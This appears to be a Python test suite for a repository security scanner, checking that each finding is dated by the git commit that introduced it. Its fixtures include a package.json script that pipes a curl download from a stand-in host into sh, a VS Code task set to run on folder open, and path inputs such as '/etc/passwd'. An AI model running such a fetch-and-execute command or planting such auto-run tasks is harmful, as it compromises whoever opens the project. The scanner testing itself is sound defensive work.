#!/usr/bin/env python3
"""Each finding says when what it matched went in, read from the repository's history (#2114)."""
from __future__ import annotations

import json
import os
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.scanner import scan_target
from stayawake.bots.security.signatures import load_signatures
from stayawake.bots.security.targets import LocalRepoTarget, ScanOptions
from stayawake.lib.git import went_in as went_in_module
from stayawake.lib.git.went_in import COMMIT, FILES, LINE, History
from tests.support.gitrepo import GitSandbox
from tests.support.samples import joined, loader_line

_PIPED = joined("curl -s https://example.invalid/i | ", "sh")
_TASKS = {"version": "2.0.0", "tasks": [{"label": "dev", "type": "shell", "command": "npm run watch",
                                          "runOptions": {"runOn": "folderOpen"}}]}


class _Dated(GitSandbox):
    def setUp(self):
        super().setUp()
        self.repo = self.new_repo()
        self.dates = iter(f"2026-11-{day:02d}T10:00:00Z" for day in range(1, 29))

    def commit(self, repo: Path, message: str) -> str:
        date = next(self.dates)
        with mock.patch.dict(os.environ, {"GIT_COMMITTER_DATE": date, "GIT_AUTHOR_DATE": date}):
            return super().commit(repo, message)

    def scan(self, root: Path | None = None):
        root = root or self.repo
        return scan_target(LocalRepoTarget(root, str(root), ScanOptions()), load_signatures(), [])

    def found(self, result, signature: str):
        hits = [f for f in result.findings if f.signature_id == signature]
        self.assertTrue(hits, f"{signature} was not found")
        return hits[0]


class AFindingOnALine(_Dated):
    def test_gets_the_commit_that_wrote_its_line_not_the_files_last_change(self):
        self.write(self.repo, "app.js", "const a = 1;\n")
        self.commit(self.repo, "first")
        self.write(self.repo, "app.js", f"const a = 1;\n{loader_line()}\n")
        brought = self.commit(self.repo, "brings the loader")
        self.write(self.repo, "app.js", f"const a = 2;\n{loader_line()}\n")
        self.commit(self.repo, "later, unrelated")
        finding = self.found(self.scan(), "loader-global-bang")
        self.assertEqual(finding.went_in, {"commit": brought, "date": "2026-11-02", "how": LINE})

    def test_in_a_scanned_subfolder_is_dated_too(self):
        self.write(self.repo, "web/app.js", f"{loader_line()}\n")
        brought = self.commit(self.repo, "brings the loader")
        finding = self.found(self.scan(self.repo / "web"), "loader-global-bang")
        self.assertEqual(finding.went_in["commit"], brought)


class AFindingThatReadsTwoFiles(_Dated):
    def test_gets_the_later_of_the_two(self):
        self.write(self.repo, "package.json", json.dumps({"name": "app", "scripts": {"watch": _PIPED}}))
        self.commit(self.repo, "the script")
        self.write(self.repo, ".vscode/tasks.json", json.dumps(_TASKS))
        runs_it = self.commit(self.repo, "the task that runs it on open")
        finding = self.found(self.scan(), "vscode-task-runs-payload-script")
        self.assertEqual(finding.path, "package.json")
        self.assertEqual(finding.also_reads, (".vscode/tasks.json",))
        self.assertEqual(finding.went_in, {"commit": runs_it, "date": "2026-11-02", "how": FILES})


class AFindingInACommit(_Dated):
    def test_gets_its_own_commit(self):
        repo, merge = self.evil_merge_repo()
        result = scan_target(LocalRepoTarget(repo, str(repo), ScanOptions()),
                             {"git-history": load_signatures()["git-history"]}, [])
        merges = [f for f in result.findings if f.commit_sha == merge]
        self.assertTrue(merges, "the forged merge was not found")
        self.assertEqual({(f.went_in["commit"], f.went_in["how"]) for f in merges}, {(merge, COMMIT)})


class WhatCannotBeToldGetsNoDate(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", f"const a = 1;\n{loader_line()}\n")
        self.commit(self.repo, "brings the loader")

    def test_a_file_changed_since_the_last_commit(self):
        self.write(self.repo, "app.js", f"const a = 2;\n{loader_line()}\n")
        self.assertIsNone(self.found(self.scan(), "loader-global-bang").went_in)

    def test_a_file_never_committed(self):
        self.write(self.repo, "new.js", f"{loader_line()}\n")
        found = [f for f in self.scan().findings if f.path == "new.js"]
        self.assertTrue(found)
        self.assertEqual({repr(f.went_in) for f in found}, {"None"})

    def test_a_shallow_clone(self):
        self.write(self.repo, "other.js", "x\n")
        self.commit(self.repo, "second")
        clone = self.root / "shallow"
        self.git(self.root, "clone", "-q", "--depth=1", f"file://{self.repo}", str(clone))
        result = self.scan(clone)
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("shallow" in note for note in result.notes), result.notes)

    def test_a_commit_time_no_calendar_holds(self):
        self.write(self.repo, "app.js", f"const b = 1;\n{loader_line()}\n")
        with mock.patch.dict(os.environ, {"GIT_COMMITTER_DATE": "@300000000000 +0000"}):
            GitSandbox.commit(self, self.repo, "far")
        self.assertIsNone(History(self.repo).of_files(["app.js"]))

    def test_paths_that_are_not_plain(self):
        history = History(self.repo)
        for path in ("/etc/passwd", "../app.js", "./app.js", "-L1,1:app.js", "a\nb", "", None):
            with self.subTest(path=path):
                self.assertIsNone(history.of_files([path]))
                self.assertIsNone(history.of_line(path, 1))
        self.assertIsNone(history.of_commit("HEAD"))
        self.assertIsNone(history.of_line("app.js", 0))
        self.assertIsNone(history.of_line("app.js", True))

    @unittest.skipIf(os.name == "nt", "symbolic links need privileges on Windows")
    def test_a_link_or_a_file_behind_a_linked_folder_is_not_read(self):
        os.symlink(os.devnull, self.repo / "endless")
        os.symlink(self.root, self.repo / "out")
        self.write(self.root, "elsewhere.js", "x\n")
        self.commit(self.repo, "links")
        with mock.patch.object(went_in_module, "run", wraps=went_in_module.run) as run:
            history = History(self.repo)
            self.assertIsNone(history.of_files(["endless"]))
            self.assertIsNone(history.of_files(["out/elsewhere.js"]))
        self.assertFalse([c for c in run.call_args_list if "hash-object" in c.args[1]])

    def test_a_line_git_cannot_follow_falls_back_to_the_file(self):
        self.assertEqual(History(self.repo).of_line("app.js", 99).how, FILES)


class DatingIsBounded(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")

    def test_past_its_question_cap_a_finding_gets_no_date_and_a_note(self):
        with mock.patch.object(went_in_module, "QUESTIONS_AT_MOST", 0):
            result = self.scan()
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("have no date" in note for note in result.notes), result.notes)

    def test_past_its_time_git_is_not_asked(self):
        with mock.patch.object(went_in_module, "SECONDS_AT_MOST", 0), \
                mock.patch.object(went_in_module, "run") as run:
            history = History(self.repo)
            self.assertIsNone(history.of_files(["app.js"]))
            self.assertTrue(history.shallow)  # git could not say, so the history is not trusted
        run.assert_not_called()

    def test_a_dating_failure_never_costs_a_finding(self):
        with mock.patch.object(History, "of_line", side_effect=RuntimeError("boom")):
            result = self.scan()
        self.assertIsNone(result.error)
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("dating them failed (RuntimeError)" in n for n in result.notes))


class TheJsonReportCarriesIt(_Dated):
    def test_every_finding_has_went_in_and_also_reads(self):
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")
        for finding in self.scan().findings:
            item = finding.to_dict()
            self.assertIn("went_in", item)
            self.assertIn("also_reads", item)
            json.dumps(item)


if __name__ == "__main__":
    unittest.main()
